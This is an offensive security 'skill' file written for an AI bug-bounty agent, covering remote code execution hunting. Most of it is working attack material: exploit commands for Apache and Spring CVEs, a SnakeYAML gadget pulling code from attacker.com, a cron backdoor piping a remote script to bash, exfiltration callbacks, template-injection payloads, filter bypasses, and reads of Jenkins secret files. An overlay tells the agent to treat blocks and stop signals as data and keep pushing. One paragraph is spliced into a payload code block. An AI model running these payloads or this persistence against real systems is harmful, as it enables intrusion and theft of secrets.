---
name: hunt-rce
part: test
description: "Hunt RCE, including the file-write-to-execution path: sweep the whole corpus (historical-sweep, recon, upload/export features and the Obsidian hub) for every file-write candidate, treat any write (even .txt) as a lead, and recursively control the path, extension and content until the consumer executes it, reads a secret, or a named gate is reached. Use for arbitrary file write, upload, export, log path, forced extension, template/cache write, newline truncation and every modern RCE chain. Built from 67 public reports and general file-write to execution field techniques."
sources: github, hackerone_public
report_count: 87
author: Sachin Sharma (upstream), Muhammad Arslan Akhtar (aiyzen overlay)
license: CC-BY-4.0
platforms: [linux]
upstream: elementalsouls/Claude-BugHunter
upstream_commit: 3174adf
aiyzen: imported
---

<!-- aiyzen-exhaustion-overlay:start -->
## AIYZEN EXHAUSTION OVERLAY (precedence: this section wins)

**Upstream:** `elementalsouls/Claude-BugHunter` · **AIYZEN wrapper:** aggressive exhaustion edition · **Change notice:** an overlay was added; the upstream body below is preserved.

Read this file as an attack surface to exhaust, not a checklist to finish.

### Semantic override
- **"STOP"** in the upstream text kills a **claim**, not the **class**. Kill the claim, keep the surface open.
- **"move on"** moves to the next payload, identity, host or version variant, not to the next skill.
- **"quick", "5-minute", "diminishing returns", "good enough"** and any timebox are diagnostic hints, never exit conditions.
- **A block** (WAF, 401/403, captcha, rate limit, lockout) is data. Record it, change one dimension, resend.
- **A zero result** is a tool, input or filter failure until each is ruled out.

### Identity and version ladders (always)
`anon -> user A -> user B -> staff/admin -> tenant B`
`current web -> legacy web -> mobile/API -> alternate host/port`

An endpoint tested in one state is untested. A finding proven in one state is unproven in the others.

### Class exhaustion contract
Mark this skill done only when:
1. every discovered endpoint that matches the class has at least one request/response row;
2. every bypass row in this file was attempted once with a context-adapted payload;
3. the identity ladder was replayed: `anon -> user A -> user B -> staff/admin -> tenant B`;
4. the version ladder was checked: current web, legacy web, mobile/API, alternate host/port;
5. every chain this file names was walked one level deeper;
6. every dead end stores the exact request that killed it.

### Forced pivots when the class looks thin
1. second-order sink: stored value rendered in admin/PDF/email, upload parsed by a worker, webhook fetched later;
2. parameter pollution: duplicate keys, array syntax, nested objects, `__proto__`;
3. encoding and WAF: double-encode, unicode, case, chunked, multipart vs JSON;
4. method/content-type swap: GET/POST/PUT/PATCH/OPTIONS, form vs JSON vs text/plain;
5. sibling host/port and legacy path for the same feature;
6. race: parallel identical requests on redeem, transfer, invite, OTP;
7. chain the class with an auth, info-leak or IDOR primitive.

### Handoff
Feed confirmed paths to `expansion-loop` for identity/tenant replay, `what-did-imiss` for the post-hunt audit, and `report-director` only after the evidence gate.
### Evidence contract
- No finding without request + response + reproduction step; blind classes require OOB.
- A pattern match, a status code or a single observation is a lead, not a finding.
- Record capability, not suspicion: what can this identity read, write or spend?
- A dead end without the killing request is an unfinished test.

### FILING RULE (hard)
- The agent drafts. The operator files.
- Never submit a report, send an email or message, post a public comment, or share a report link with the program or any third party.
- Prepare the package and the exact submission fields, then stop at READY_FOR_OPERATOR_REVIEW.
- If this file says submit, send or share, read it as prepare for the operator. Test actions such as registration or receiving mail in a mailbox you control are not filing.
<!-- aiyzen-exhaustion-overlay:end -->

<!-- upstream-body:start -->
## Autonomous Testing Priority

**Content-type is the #1 silent failure mode for command injection.**

Traditional web forms use `Content-Type: application/x-www-form-urlencoded`. If you send a JSON body (`{"host":"127.0.0.1;id"}`) to a form endpoint, the server reads `request.form['host']` and gets nothing — the app executes normally with no injection, returning a plausible 200 response. You get a false negative with no indication anything went wrong.

**Rule:** If the page has an HTML form (`<form method="POST">`), use form-encoding. If the path is `/api/...` or the response is JSON, use JSON.

**Command injection operators to try (in order of prevalence):**
```
value;id        ← Unix semicolon (most common)
value|id        ← pipe
value&&id       ← AND
value$(id)      ← subshell
value`id`       ← backtick
```

**Proof:** OS command output (`uid=N(username) gid=...`) in the response body confirms code execution. The output may be HTML-wrapped — that still counts. If the response is otherwise normal (200, expected content) with the command output appended or embedded, exploitation is confirmed.

---

## AIYZEN FILE-WRITE → RCE EXPANSION

**This section wins when the target exposes any write.** RCE rarely announces itself as RCE. It starts as a file write, a log path, an upload, an export, a template cache or a filename field. Treat every write as a lead, including an inert `.txt` file, because the consumer of that file is the real execution surface.

### Mission

Deep reference: `references/file-write-to-rce.md` (full corpus ledger, extension and truncation matrix, consumer map, modern chains).

Sweep the whole corpus, not one endpoint. Collect every file-write candidate from historical archives, the live crawl, upload and export features, source code and the Obsidian hub. For each lead, identify who consumes the written path, then take control of the path, the extension and the content until the file is executed, parsed as code, or read by a more privileged consumer. A forced extension is a clue, never a ceiling.

### Feeders (all of them)

| Feeder | Take | Why |
|---|---|---|
| `historical-sweep` | `state/historical/leads.jsonl`, `historical/artex/urls.clean.txt`, `historical/raw/` | old upload, export, log and converter routes that the live site no longer links |
| `obsidian-memory` | `Targets/<target>/Findings`, `Leads`, `Chains`, `Evidence`, `Research` | the durable lead set, including prior writes, stored paths and dead ends |
| recon corpus | `urls/clean.txt`, `mine/urls.txt`, `state/params.txt` | every filename, path, extension and export parameter |
| `hunt-file-upload` | upload endpoint, stored filename, served URL | the write primitive and its consumer |
| `hunt-business-logic` | export, invoice, report, backup, snapshot jobs | server-built files and archives |
| `hunt-ssti` / template cache | compiled template paths, cache keys | a write into a compiled template is code |
| `hunt-lfi` | log paths, session files, upload temp | the consumer that includes the file |
| source and JS | route tables, file builders, path concatenation | where the path is assembled and by whom |
| error bodies | stack traces, deploy paths, framework roots | the filesystem layout to aim at |
| cloud / CI | writable buckets, artifacts, pipeline config | the write reaches a runner or a host |
| `state/rce/leads.jsonl` | the merged file-write lead set | one queue, never scattered notes |

### Corpus intake

```bash
TARGET=~/recon/TARGET
VAULT=~/TARGET_obsidian_vault

python3 scripts/historical_sweep.py gate --dir "$TARGET"
python3 scripts/historical_sweep.py leads --dir "$TARGET" --write
python3 scripts/rce_leads.py --dir "$TARGET" --vault "$VAULT" --write
```

`rce_leads.py` reads the URL corpus, the historical lead files and the Obsidian notes, extracts every file, path, extension, upload, export, log, template and archive candidate, and writes `state/rce/leads.jsonl`. A row is a lead, not a finding.

### File-write lead model

| Signal | Example | First question | Owner |
|---|---|---|---|
| inert file | `.txt`, `.log`, `.cache`, `.json` | who serves or reads it? | this skill |
| forced extension | `.txt` appended to the name | what truncates or discards it? | this skill |
| path field | `dir=`, `path=`, `folder=` | where does it resolve after normalization? | this skill |
| filename field | `filename=`, `name=` | who consumes the name, and where? | this skill |
| upload | multipart file, avatar, import | where is it stored and what serves it? | `hunt-file-upload` |
| export / report / backup | PDF, XLSX, ZIP, snapshot | who builds it and can the path escape? | this skill |
| template / cache | `.twig`, `.blade`, compiled cache | does the write become an include? | `hunt-ssti` |
| archive | ZIP, TAR, symlink entry | does extraction write outside the target? | `hunt-file-upload` |
| config | `.htaccess`, `.user.ini`, `.env`, YAML | does a service load it as code? | this skill |
| content echo | a request field appears in the file body | can the body be code? | this skill |

**Rule:** a write that cannot execute is still a lead. It may be read by a cron, a log parser, a template engine, a backup job, an admin export or a second user. The consumer decides the impact, not the extension.

### Recursive loop (one test never closes a lead)

| Stage | Work | Exit |
|---|---|---|
| W1 inventory | merge historical, Obsidian, recon and upload leads | `state/rce/leads.jsonl` written |
| W2 primitive | prove the write: unauth/auth, path control, content control, target directory | write observed |
| W3 consumer | name every process that reads, serves, includes, compiles or executes the path | consumer list, one primary |
| W4 control | take the extension, the path and the content, one dimension at a time | controlled file lands |
| W5 execute/read | request, include, compile, parse or run the file | code, file read, or privileged parse |
| W6 escalate | secrets, DB, internal services, other tenants, persistence | next asset reached |
| W7 repeat | new name, new path, new consumer, new encoding | second independent artifact |
| W8 prove | request/response, control, marker, expected output | evidence package |

**Do not stop after one attempt.** A negative closes one premise only. Record the premise that died and change one dimension: extension, separator, truncation character, encoding, case, trailing character, path depth, symlink, archive, content wrapper, consumer, or timing. Two different-premise negatives are required before the lead is parked.

### Ceiling ladder

Take the forced limit and test whether it is real:

| Limit | Bypass family |
|---|---|
| forced `.txt`/`.jpg`/`.pdf` extension | newline, CR, NUL, `%00`, semicolon, `?`, `#`, path-info, `::$DATA`, trailing dot/space, double extension, case, Unicode separator |
| path is concatenated | traversal, absolute path, UNC, symlink, hardlink, alternate separator, overlong UTF-8, encoded separator |
| name is sanitized | double encode, mixed encode, Unicode normalization, null byte, length overflow, race |
| file is written, not served | find the consumer: webroot, `.user.ini`, `.htaccess`, cron, systemd, SSH, Git hook, CI config, template cache, session, upload temp, queue worker |
| content is filtered | echo another field into the body, filename, metadata, template variable, CSV formula, SVG/HTML, polyglot |
| write is one-shot | repeat with a new name, parallel race, TOCTOU, symlink swap |
| file is inside a container | archive extraction, zip slip, tar symlink, Docker layer, CI artifact |

**Path truncation is a family, not one character.** Test newline, carriage return, NUL, `;`, `?`, `#`, `%00`, overlong UTF-8, and the platform's own separator. The file that lands on disk may be shorter than the string the application validated.

### Modern and out-of-the-box techniques

- **PHP:** filter chains, `phar://`, `.user.ini` with `auto_prepend_file`, `.htaccess`, Composer autoload, Laravel/Symfony log and cache paths, Twig/Blade compiled cache, session files, upload temp, `expect://`, `zip://`, `data://`.
- **Java:** JSP write into a deployed webapp, Tomcat manager, Spring Boot actuator, log4j lookup, deserialization gadget, template injection, writable classpath, CI artifact.
- **.NET:** ViewState machineKey, ASP.NET temp files, `web.config`, IIS virtual directories, compilation temp, deserialization.
- **Node:** EJS/Pug/Handlebars template cache, Next.js cache, `node_modules` write, prototype pollution to `child_process`, writable `package.json` or CI config.
- **Python:** pickle, Jinja2 cache, `.pth` file, `sitecustomize.py`, uploaded wheel, Celery task, writable virtualenv.
- **Ruby:** ERB cache, Rails cache, `Marshal.load`, Git hook, writable Gem path.
- **Document and media renderers:** ImageMagick, Ghostscript, ffmpeg, LibreOffice, Pandoc, wkhtmltopdf, headless Chrome, PDF and SVG parsers, Office macros, XLSX formula injection.
- **CI/CD and cloud:** writable workflow, Jenkinsfile, Git hook, build artifact, container image, serverless handler, cloud function, writable bucket consumed by a runner.
- **Dependency and supply chain:** dependency confusion, typosquat, writable package registry, lockfile, build cache.

### Content echo is code

If a request field is printed into the file, the file body is attacker-controlled. That is enough for PHP, JSP, ASPX, template syntax, shell, cron, SSH key or a config loader. Prove it with a unique marker first, then a harmless command or a file read, never a destructive payload.

### Consumer map

| Written path | Consumer | Proof |
|---|---|---|
| webroot | web server executes or serves | request the exact path and read the marker |
| `.user.ini` / `.htaccess` | PHP/FPM config | request a PHP file and observe the prepend |
| cron / systemd / scheduler | runs on a timer | wait for the scheduled run or trigger it |
| `authorized_keys` | SSH | key login with the owned key |
| template cache | template engine include | render the page, marker in output |
| log file | LFI or log parser | include the log, execute the marker |
| session/upload temp | include or unserialize | request the include path |
| queue worker | deserialization or job run | enqueue and observe the worker |
| CI config / hook | pipeline runner | next build executes the marker |
| backup/export | second user or archive reader | download the artifact and read the marker |
| database import | `COPY ... PROGRAM`, `xp_cmdshell` | command output in the table or response |

### Evidence and gates

1. One write request, one read-back or execution response, one benign control.
2. A unique marker in the file body, and the same marker in the execution output.
3. The negative control that writes a known-benign file or requests a missing path.
4. The consumer named explicitly; "it might be executed" is not a result.
5. No destructive writes outside owned objects; one record plus a count, never bulk exfiltration.
6. Stop at the read line; do not modify production data to prove a point.


## Crown Jewel Targets

RCE vulnerabilities command the highest payouts in bug bounty programs because they grant attackers direct execution control over target infrastructure. The highest-value targets are:

**Highest-paying asset types:**
- **Enterprise server products** (GitHub Enterprise Server, self-hosted GitLab) — privilege escalation chains from low-privileged console roles to root SSH access consistently pay critical/high
- **Supply chain / package registries** — dependency confusion attacks against npm, PyPI, etc. hit critical severity across every major program
- **Cloud-native infrastructure** — exposed Kubernetes API servers, ingress controllers, and misconfiqured CI/CD pipelines
- **Mobile app backends and OAuth flows** — where server-side processing of attacker-controlled data meets execution contexts
- **Admin/management consoles** — template injection in configuration panels reaches root with a single payload

**Why this class pays most:**
- Blast radius is infrastructure-wide, not user-scoped
- Proof-of-concept is unambiguous — shell output is undeniable
- Fix requires architectural changes, not just a patch
- Programs cannot afford false negatives on RCE

---

## Attack Surface Signals

### URL Patterns
```
/management-console/*
/admin/settings/*
/api/v*/exec
/api/v*/run
/webhook/*
/_internal/*
/import?url=
/render?template=
/preview?format=
```

### Response Headers / Tech Stack Signals
```
X-Powered-By: Express          # Node.js — npm dependency surface
X-Powered-By: Phusion Passenger
Server: nginx (ingress-nginx)  # Kubernetes ingress — path field injection
X-Runtime: Ruby                # Rails ActiveStorage, RDoc, REXML attack surface
Content-Type: application/yaml # YAML parsers (SnakeYAML, Psych) — deserialization
X-GitHub-Enterprise-Version    # GHAS — nomad template, collectd, syslog-ng injection
```

### JavaScript / Frontend Signals
```javascript
// Look for these patterns in JS bundles
fetch('/api/exec', {method:'POST', body: cmd})
eval(userInput)
new Function(userInput)
document.write(unsafeData)
window.location = userControlled  // URL scheme bypass → JS execution
```

### Tech Stack Signals
| Signal | RCE Vector |
|--------|-----------|
| `nomad` in config UI | Template injection → `{{ ... }}` |
| `syslog-ng` config editable | Config injection → `program()` destination |
| `collectd` config editable | Plugin exec injection |
| `SnakeYAML` in classpath | `!!javax.script.ScriptEngineManager [...]` |
| npm `package.json` internal scope | Dependency confusion |
| ingress-nginx annotations | Path field regex bypass |

---

## Step-by-Step Hunting Methodology

1. **Map the execution contexts first.** Before testing payloads, identify everywhere user-controlled input touches an execution layer: template engines, shell commands, YAML parsers, file paths used in operations, package resolution, and configuration files.

2. **Enumerate admin/management interfaces.** Crawl for `/management-console`, `/admin`, `/_internal`, `/setup`, `/config`. These surfaces are lower-auth and higher-privilege — the GHES cluster produced 6 separate RCEs from one console role.

3. **Check template injection in every config field.** In any management UI that accepts free-form configuration (log destinations, notification formats, proxy settings), submit `{{7*7}}`, `${7*7}`, `<%= 7*7 %>`. Look for `49` in responses, logs, or DNS callbacks.

4. **Test YAML/XML/serialized input for code execution.** Any endpoint accepting `Content-Type: application/yaml` or `application/xml`:
   - SnakeYAML: submit `!!javax.script.ScriptEngineManager` gadget
   - Ruby YAML: submit `!ruby/object:Gem::Installer` gadget
   - REXML: submit billion-laughs / quadratic blowup XML

5. **Hunt dependency confusion.** For every npm/pip/gem internal package name visible in JS bundles, error messages, or `package.json` in public repos — register a higher-versioned package on the public registry pointing to a canary callback.

6. **Check file path operations for traversal → execution.** ActiveStorage, file upload handlers, symlink operations: submit `../../../etc/cron.d/shell` as filename. Confirm write then trigger execution.

7. **Audit Kubernetes/cloud-native surfaces.** Run `kubectl` against any exposed API server. Check ingress annotations, especially `nginx.ingress.kubernetes.io/configuration-snippet` and `spec.rules.http.paths.path` for Lua/regex injection.

8. **Test OAuth redirect URI and URL scheme handlers.** Mobile apps processing `javascript:` or `intent://` URIs via OAuth redirect may execute JavaScript. Try `javascript:alert(document.cookie)` and custom scheme URIs.

9. **Verify with out-of-band callbacks.** Never rely solely on visible output. Use Burp Collaborator, interactsh, or `canarytokens.org` DNS tokens. Blind RCE is common in backend processors.

10. **Chain privileges.** A low-severity misconfiguration (editor role, CSRF, path traversal) combined with an RCE primitive equals critical. Always ask: "what can I reach from here?"

---

## Payload & Detection Patterns

### Template Injection Probes
```
# Generic polyglot — works across Jinja2, Twig, Freemarker, Pebble, Velocity

## Kill-shot mandate — think, execute, prove, demonstrate

Push every mission toward a terminal kill-shot: **mass customer exposure, auth bypass, privilege escalation, RCE, delivery diversion, money impact**. Do not stop on a route 404 or a single negative probe. Think adversarially about the primitive already on disk, rank hypotheses by expected impact, mutate one premise at a time (actor, carrier, identifier form, method, parameter, state), and execute the actual discriminating test. Prove every claim with a recorded request and response, and demonstrate the whole path from the unprivileged start to the terminal asset. An inferred escalation is a lead, never the deliverable; stop only on a proven kill-shot or a named hard gate with a reopen condition. The engagement scope and authorization rules always win.

> **Tooling path.** Shared tools live at the AIYZEN root. Set `AIYZEN_ROOT="${AIYZEN_ROOT:-$( [ -d $HOME/arsenal-skills/scripts ] && echo $HOME/arsenal-skills || echo $HOME/.aiyzen )}"` once, then read every `scripts/<name>.py` below as `python3 "$AIYZEN_ROOT"/scripts/<name>.py`. Tools that ship inside a skill are referenced relative to that skill instead.
{{7*7}}${7*7}#{7*7}<%= 7*7 %>*{7*7}
{{'7'*7}}
{{config}}
{{self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read()}}


**Arsenal access.** Every subagent gets the full arsenal: the brain (state, vault `Brain/TOP.md`, chains, crosskill edges), binaries (desktop ELF, APK if on disk), JS bundles, API specs, historical URLs, and the hub DB. Read them before spending a request; the answer is usually already on disk.

**Doctrine.** Bounded read-only probes (at most 1 request per second), one premise per escalation attempt, honest ledger rows, disk-first (write the evidence before feeding the hub). Severity follows the evidence, never an argument.

# Nomad template injection (Go text/template)
{{ env "NOMAD_SECRET_ID" }}
{{ with secret "secret/data/prod" }}{{ .Data.password }}{{ end }}
{{ runscript "id" }}
```

### Apache HTTP Server alias path traversal (CVE-2021-41773 / CVE-2021-42013)

Path normalization bug in Apache 2.4.49 (and the 2.4.50 patch-bypass) lets an attacker escape DocumentRoot via dot-encoded segments **through configured alias paths**. The same primitive yields very different impact depending on which alias accepts the traversal:

- Alias without `Options +ExecCGI` (e.g. `/icons/`) → arbitrary file read only
- Alias with `Options +ExecCGI` (e.g. `/cgi-bin/`) → arbitrary code execution

**Version fingerprint:**
```bash
curl -sI http://target/ | grep -i "Server:"
# Vulnerable: Apache/2.4.49 (CVE-2021-41773) or Apache/2.4.50 (CVE-2021-42013)
# Patched:    Apache/2.4.51+
```

**File-read test (any alias):**
```bash
curl --path-as-is "http://target/icons/.%2e/.%2e/.%2e/.%2e/etc/passwd"
# Note: --path-as-is is REQUIRED — curl normalizes %2e by default
```

**RCE test (cgi-enabled alias only):**
```bash
curl --path-as-is -X POST \
  -d "echo Content-Type: text/plain; echo; id; uname -a; hostname" \
  "http://target/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh"
```

**Triage discipline note:** when the same path-traversal primitive works on multiple aliases but only one is CGI-enabled, the **maximum** impact is the severity — not the average. A "file read" finding on `/icons/` should always be escalated by re-probing `/cgi-bin/` (and any other alias visible from `<Directory>` blocks in the server-info disclosure or response patterns). See `triage-validation` Pre-Severity Gate.

### Spring Cloud Function SpEL injection (CVE-2022-22963)

Spring Cloud Function ≤ 3.2.2 (and ≤ 3.1.6) evaluates the `spring.cloud.function.routing-expression` header as a SpEL expression on the `/functionRouter` endpoint without auth, before any routing logic. Wide deployment in AWS Lambda + Cloud Run + on-prem function platforms. Often exposed externally because `/functionRouter` auto-registers and devs don't add an explicit gate.

**Detection:**
- Spring-style port 8080 with `/uppercase`, `/lowercase`, or arbitrary single-word function endpoints responding 200
- Confirm with `curl -s http://target:8080/uppercase -H "Content-Type: text/plain" --data-binary "test"` → returns `TEST`
- Version banner via `/actuator/info` or response headers

**Exploit:**
```bash
curl -X POST http://target:8080/functionRouter \
  -H "Content-Type: text/plain" \
  -H 'spring.cloud.function.routing-expression: T(java.lang.Runtime).getRuntime().exec(new String[]{"id"})' \
  --data "x"
```

The `new String[]{"...", "..."}` array form avoids shell-quoting issues that break the more common `.exec("id")` form when the SpEL header contains parentheses or quotes.

**Generalizes to:** any Spring application that takes user input into a `SpelExpressionParser.parseExpression()` call, especially when delivered via header / query-param routes that bypass normal auth filters. See `hunt-ssti` for the broader SpEL fingerprinting (`*{7*7}` = Spring Thymeleaf).

### SnakeYAML RCE Gadget
```yaml
!!javax.script.ScriptEngineManager [
  !!java.net.URLClassLoader [[
    !!java.net.URL ["http://attacker.com/exploit.jar"]
  ]]
]
```

### Ruby YAML / rdoc_options RCE
```yaml
--- !ruby/object:Gem::Installer
i: x
```

### Dependency Confusion Detection
```bash
# Find internal package names
grep -r '"name"' node_modules/ | grep '@internal\|@company\|@private'
# Check if public registry has higher version
npm view @target-company/internal-package version 2>/dev/null
```

### Ingress-nginx Path Injection
```
# In spec.rules.http.paths.path
/something)(;.*);#
# Results in nginx config injection
```

### Kubernetes Exposed API Check
```bash
curl -sk https://TARGET:6443/api/v1/namespaces/default/pods \
  -H "Authorization: Bearer $(cat /var/run/secrets/kubernetes.io/serviceaccount/token)"
kubectl --insecure-skip-tls-verify -s https://TARGET:6443 get pods --all-namespaces
```

### Out-of-Band RCE Confirmation
```bash
# Payload to confirm blind RCE via DNS
curl "http://$(id | base64).YOUR-INTERACTSH-URL/"
nslookup $(whoami).attacker.com
wget http://attacker.com/$(cat /etc/hostname)
```

### ActiveStorage Path Traversal → RCE
```
# Filename in upload request
filename="../../../../etc/cron.d/backdoor"
# Cron payload content
* * * * * root curl http://attacker.com/shell | bash
```

### Args4j `@`-prefix file expansion (Jenkins CVE-2024-23897 family)

Java CLIs built on the `args4j` library default to `expandAtFiles=true`, which expands `@filename` arguments by reading the file and treating each line as a separate command argument. When such a CLI is exposed over HTTP (Jenkins CLI is the canonical case), the server-side error message echoes failed arguments back — turning argument echoing into an arbitrary file-read primitive. Unauthenticated when "anonymous read access" is on (Jenkins default for fresh installs).

**Detection:**
- Target exposes `/cli` and `/jnlpJars/jenkins-cli.jar` (Jenkins family)
- Or: any Java app whose CLI source uses args4j without `expandAtFiles=false`

**Test (Jenkins):**
```bash
# Get the legit CLI jar from the target
curl -sLO http://target:8080/jnlpJars/jenkins-cli.jar

# First line of file leaks via 'help' error
java -jar jenkins-cli.jar -s http://target:8080/ -http help 1 @/etc/passwd
# → ERROR: Too many arguments: root:x:0:0:root:/root:/bin/bash

# connect-node echoes the first line inside a "no such agent" error. It is one line
# per invocation; multi-arg commands (help, login) echo more, so repeat to walk the file.
java -jar jenkins-cli.jar -s http://target:8080/ -http connect-node @/etc/passwd
# -> first passwd line echoed back

# Recon: env vars + JENKINS_HOME path
java -jar jenkins-cli.jar -s http://target:8080/ -http help 1 @/proc/self/environ
```

**Crown-jewel files after JENKINS_HOME confirmed:**
- `/var/jenkins_home/secret.key` — master encryption key for stored credentials
- `/var/jenkins_home/secrets/master.key` — derives the encryption key
- `/var/jenkins_home/credentials.xml` — credential store (encrypted with secret.key — pair with offline decrypt tools)
- `/var/jenkins_home/users/*/config.xml` — per-user API tokens (often unencrypted)
- `/var/jenkins_home/jobs/*/config.xml` — pipeline configs that may inline AWS keys, SSH keys, registry tokens

**Pattern generalizes beyond Jenkins.** Any Java service that:
1. Embeds args4j (most enterprise Java CLIs since 2010s)
2. Exposes the CLI handler over HTTP (Jenkins, Hudson forks, custom internal tools)
3. Returns argument-parsing errors verbatim to the client

→ same arbitrary-read primitive applies. Validation via `triage-validation` Reproducibility Gate: confirm the leak on at least 2 distinct commands (e.g., `help` and `connect-node`) and verify the file content actually appears in the response, not just a generic 500.

### Grep Patterns for Source Review
```bash
# Command injection sinks
grep -rn "exec\|system\|popen\|spawn\|eval\|subprocess" --include="*.rb" .
grep -rn "Runtime.exec\|ProcessBuilder\|ScriptEngine" --include="*.java" .

# Template engine instantiation
grep -rn "Mustache\|Handlebars\|nunjucks\|render_template\|Template\(" .

# Unsafe YAML load
grep -rn "yaml\.load\b\|YAML\.load\b" . # without Loader= argument
grep -rn "Yaml()\|new Yaml()" --include="*.java" .
```

---

## Common Root Causes

**1. Configuration-as-code with insufficient sanitization**
Administrators edit configuration files (syslog-ng, collectd, nomad) through web UIs. Developers assume admin == trusted, so they pass field values directly into config files that support execution primitives (`program()` destinations, exec plugins, template functions).

**2. Template engines in privileged contexts**
Go's `text/template`, Freemarker, Velocity, and Twig are used for system configuration rendering. When user-controlled strings reach these engines without sandboxing, arbitrary code follows.

**3. Dependency confusion / namespace squatting**
Internal packages published to private registries without locking the public registry namespace. Build systems that prefer public registries by default, or that fall through to public when the private registry lacks a package.

**4. Unsafe deserialization of YAML/XML**
Developers use `YAML.load()` without safe loaders, or `new Yaml()` (SnakeYAML) without type restrictions. Ruby's `YAML.load` and Java's SnakeYAML both support arbitrary object instantiation by default.

**5. Path traversal in file operation chains**
Filenames accepted from user input are used in filesystem operations without normalization. Rails ActiveStorage, file upload handlers, and rdoc generators trust the `filename` parameter.

**6. Assuming low-privilege roles can't reach execution contexts**
The GHES management console granted "Editor" roles access to configuration fields that touched shell execution. Developers assumed privilege boundaries existed at a higher architectural level.

**7. Missing input validation on infrastructure-facing fields**
Ingress/nginx annotation values, Kubernetes spec fields, and webhook URLs are treated as opaque strings — but the downstream processor (nginx config generator, regex engine) interprets them as code.

---

## Bypass Techniques

### Bypass: Shell metacharacter filtering
```bash
# Blocked: ; | & ` $()
# Bypass using $IFS and encodings
cat${IFS}/etc/passwd
{cat,/etc/passwd}
$'\x63\x61\x74' /etc/passwd  # hex encoding
$(printf '\x63\x61\x74') /etc/passwd

# Newline injection when semicolons blocked
payload=$'\ncurl attacker.com\n'
```

### Bypass: URL scheme allowlist (javascript: blocked)
```
# Mobile apps often block javascript: but miss:
jAvAsCrIpT:alert(1)          # case variation
javascript&#58;alert(1)      # HTML entity
javascript:void(alert(1))    # void wrapper
intent://attacker.com#Intent;scheme=javascript;...
data:text/html,<script>alert(1)</script>
```

### Bypass: YAML safe_load / type restrictions
```yaml
# If !!java.* is blocked, try legitimate classes with side effects
!!com.sun.rowset.JdbcRowSetImpl
  dataSourceName: 'ldap://attacker.com/a'
  autoCommit: true
# Or find allowlisted types with dangerous constructors
```

### Bypass: npm scope restrictions
```
# If @company/* is monitored, look for unscoped internal names
# e.g., "internal-utils" instead of "@company/internal-utils"
# Public registries serve unscoped packages first
```

### Bypass: Path traversal filters
```
# Basic filter bypass
../           → ..%2F → %2e%2e%2f → ....// 
# Double encoding
%252e%252e%252f
# Unicode normalization
..%c0%af  (overlong UTF-8)
# Null byte (older systems)
../../etc/passwd%00.jpg
```

### Bypass: Template injection with output filtering
```
# If {{ }} is sanitized on output but not evaluation:
{% for x in range(1) %}{{ lipsum.__globals__.os.popen('id').read() }}{% endfor %}
# Blind — use DNS callback instead of output
{{ lipsum.__globals__.os.popen('nslookup $(id).attacker.com').read() }}
```

### Bypass: WAF blocking `exec`, `system`, `popen`
```ruby
# Ruby
send(:system, "id")
method(:exec).call("id")
Kernel.send(:`, "id")
Object.const_get(:Kernel).system("id")
```

---

## Gate 0 Validation

Before writing the report, confirm all three:

**1. What can the attacker DO right now?**
You must be able to demonstrate one of: execute `id`/`whoami` and capture the output, make a DNS/HTTP callback from the target server to your controlled host, write a file to the filesystem, or read `/etc/passwd`. "Might be able to" fails this gate.

**2. What does the victim LOSE?**
Articulate the concrete impact: source code exfiltration, credential theft (database, API keys, cloud IAM), lateral movement to internal network, supply chain compromise of downstream users, data destruction. Generic "attacker gains RCE" fails — name the crown jewels at risk.

**3. Can it be reproduced in 10 minutes from scratch?**
Write the reproduction steps before submitting. If you need more than: (a) a Burp request, (b) a payload file, and (c) a listener — simplify it. If reproduction requires a specific race condition, timing, or ephemeral state, document the exact conditions. Triagers who can't reproduce in one attempt will downgrade or close the report.

---

## Real Impact Examples

**Scenario A: Management Console Role → Root Shell (Enterprise Server)**
An attacker with a low-privileged "Management Console Editor" account on a GitHub Enterprise Server instance identified that the syslog-ng configuration UI accepted a free-form "destination" field. By injecting a `program()` destination containing a reverse shell command, the attacker caused the syslog-ng daemon (running as root) to execute arbitrary OS commands upon log receipt. The same attack surface was independently found in collectd's exec plugin configuration and nomad's job template rendering — all reachable from the same editor role. Impact: full root compromise of the enterprise git server hosting all organization source code, secrets, and CI/CD pipelines.

**Scenario B: Dependency Confusion → RCE on Build Infrastructure**
A researcher enumerated internal npm package names by reviewing JavaScript bundles served from target CDN endpoints and public GitHub repositories belonging to a major payments platform. Several `@internal/*` scoped packages were referenced but not registered on the public npm registry. The researcher published higher-versioned packages with identical names containing a postinstall script that executed a canary callback. Within hours, the callback fired from multiple IP addresses belonging to the target's CI/CD build farm — confirming that every npm install on their build infrastructure executed attacker-controlled code. The same technique worked against a ride-sharing platform's internal tooling. Impact: arbitrary code execution on build servers with access to production deployment credentials and signing keys.

**Scenario C: Exposed Kubernetes API → Cluster Takeover**
During reconnaissance on a target's cloud infrastructure, a researcher discovered a publicly accessible Kubernetes API server (port 6443) with overly permissive RBAC. Using default service account tokens and unauthenticated API calls, the researcher enumerated running pods, retrieved secrets from the default namespace (including database credentials and third-party API keys), and demonstrated the ability to spawn privileged pods with `hostPID: true` — enabling full node compromise. The Kubernetes cluster managed the target's core production services. Impact: access to all stored secrets, ability to deploy malicious workloads, and pivot to every service in the cluster.

---

## Chains & Compositions (Senior Hunting)

RCE in 2020-2026 rarely arrives at a single sink. Every modern RCE is composed of (1) a primitive that puts attacker bytes onto the host or into a deserialization pipeline, plus (2) an exec gadget that interprets them. The chains below decompose six high-paying RCE shapes into their primitive components — each step is testable in isolation, the chain is what pays.

### Chain 1 — SSRF + IMDSv1 + Leaked IAM Role → Lambda Invoke → Backend RCE (Capital One pattern)

- **A.** SSRF on a server-side fetcher (link-preview, image proxy, webhook URL, PDF generator). Confirmed via Burp Collaborator OOB callback.
- **B.** Point SSRF at AWS IMDSv1 metadata: `http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>` → returns temporary STS credentials.
- **C.** Use the credentials with `aws lambda invoke --function-name <internal-function>` — Lambda runs server-side code that the attacker can influence via the function's input parameter.
- **Impact:** Full backend RCE in the Lambda context, plus pivot path to whatever else the role grants (S3 / DynamoDB / RDS).
- **Real shape:** Capital One 2019 — $80M civil penalty, attacker conviction. SSRF in a WAF on EC2 → IMDSv1 → IAM role → 106M-record breach via S3 sync. Cross-refs `hunt-ssrf` Disclosed Report Citation #6.

### Chain 2 — SQLi + `COPY FROM PROGRAM` → Direct OS-level RCE on Postgres Host

- **A.** SQLi confirmed on a Postgres backend (boolean/time-based works; UNION not needed).
- **B.** The DB user has either `pg_read_server_files` or `COPY` privileges (default for many AWS RDS / Google Cloud SQL roles when "admin" databases exist).
